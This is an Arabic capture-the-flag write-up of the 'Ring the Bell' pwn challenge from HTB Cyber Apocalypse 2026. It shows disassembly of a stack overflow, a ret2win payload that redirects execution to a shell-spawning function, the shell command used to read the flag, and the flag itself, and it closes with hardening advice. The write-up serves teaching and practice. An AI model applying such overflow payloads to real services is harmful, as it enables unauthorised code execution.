---
title: "Ring the Bell — HTB Cyber Apocalypse 2026 (The Salt Crown)"
author: "Shakir Mahmood"
category: "Pwn"
difficulty: "Very Easy"
event: "HTB Cyber Apocalypse 2026 — The Salt Crown"
flag: "HTB{R1ng4_R1ng4_R1111111nG_20c6ef64ecac6120044549676b21ce3b}"
tags: [pwn, ret2win, stack-overflow, shell]
lang: ar
dir: rtl
---

# Ring the Bell

> *نمط جرس واحد يفرغ الشارع أسرع من أي أمر: ثلاث رنات قصيرة، وقفة، ثم رنتان طويلتان. إن أخطأت النمط، فسيعرف كل حارس قريب أن لا حريق هناك.*

**TL;DR** — هذا تحدي pwn من نوع ret2win بشكل مباشر. يقرأ البرنامج `0x60` بايت داخل buffer حجمه `0x20` في `main`، لذلك يمكن الوصول إلى saved return address عند الإزاحة 40. توجد دالة مخفية `bell()` عند العنوان `0x40176d` تستدعي `execl("/bin/sh", "sh", NULL)`. نرسل `b"A"*40 + p64(0x40176d)` ثم نستخدم shell لقراءة `flag.txt`.

---

## ١. Recon / first contact

قدّم التحدي ملف ELF واحدًا باسم `ring_the_bell` وخدمة TCP مولدة.

أظهر التفكيك وجود رموز مسماة، منها:

```text
main 0x40179b
bell 0x40176d
```

كانت الدالة `bell()` هي دالة الفوز:

```text
0040176d: endbr64
00401771: push     rbp
00401772: mov      rbp, rsp
00401775: mov      edx, 0
0040177a: lea      rax, [rip + 0x8de]
00401781: mov      rsi, rax
00401784: lea      rax, [rip + 0x8d7]
0040178b: mov      rdi, rax
00401793: call     0x401190
```

يشير استدعاء PLT إلى `execl`، مع سلاسل الوسائط الخاصة بـ `/bin/sh` و`sh`.

## ٢. The vulnerability, de-lored

الجزء الضعيف في `main` مباشر:

```text
004017a3: sub      rsp, 0x20
...
004017f9: lea      rax, [rbp - 0x20]
004017fd: mov      edx, 0x60
00401802: mov      rsi, rax
00401805: mov      edi, 0
0040180a: call     0x401150
```

هذا يعني `read(0, rbp-0x20, 0x60)`: قراءة 96 بايت داخل buffer محلي حجمه 32 بايت. يقع saved return address بعد:

```text
0x20 bytes buffer + 0x8 saved rbp = 40 bytes
```

## ٣. Approach & solution

لم نحتج إلى shellcode أو ROP chain طويلة لأن البرنامج يحتوي أصلًا على دالة تولد shell. الحمولة هي:

```python
payload = b"A" * 40 + struct.pack("<Q", 0x40176D)
```

بعد عودة التنفيذ إلى `bell()` تتحول العملية إلى `/bin/sh`، لذلك يرسل الاستغلال:

```text
cat flag.txt; cat /flag.txt
```

تكرار المسار غير ضار ويغطي التخطيطين الشائعين في تحديات CTF.

## ٤. Getting the flag

عند تشغيل الحل على الخدمة الحية ظهر:

```text
FLAG: HTB{R1ng4_R1ng4_R1111111nG_20c6ef64ecac6120044549676b21ce3b}
```

## Why it matters / defensive takeaways

هذا مثال كلاسيكي على أثر قراءة غير مقيدة إلى stack: إدخال واحد أكبر من اللازم يستطيع تحويل مسار التنفيذ إلى كود موجود مسبقًا. تساعد وسائل التصليب وقت البناء، لكن الإصلاح الجذري هو حصر `read` بحجم الوجهة الفعلي وإزالة دوال المساعدة ذات الامتياز من الثنائيات الإنتاجية. كما ينبغي تفعيل PIE وstack canaries وحمايات control-flow حتى لا تنجح حمولات ret2win ذات العنوان الثابت بهذه السهولة.

---

> **بقلم شاكر محمود** — HTB وإنستغرام: [@sudoshaker](https://app.hackthebox.com/users/sudoshaker) · GitHub: [drengir1](https://github.com/drengir1) · LinkedIn: [Shakir Mahmoud](https://www.linkedin.com/in/shaker-mahmoud-0726ba305/)

*جزء من سلسلة write-ups كاملة لفعالية HTB Cyber Apocalypse 2026 «The Salt Crown».*
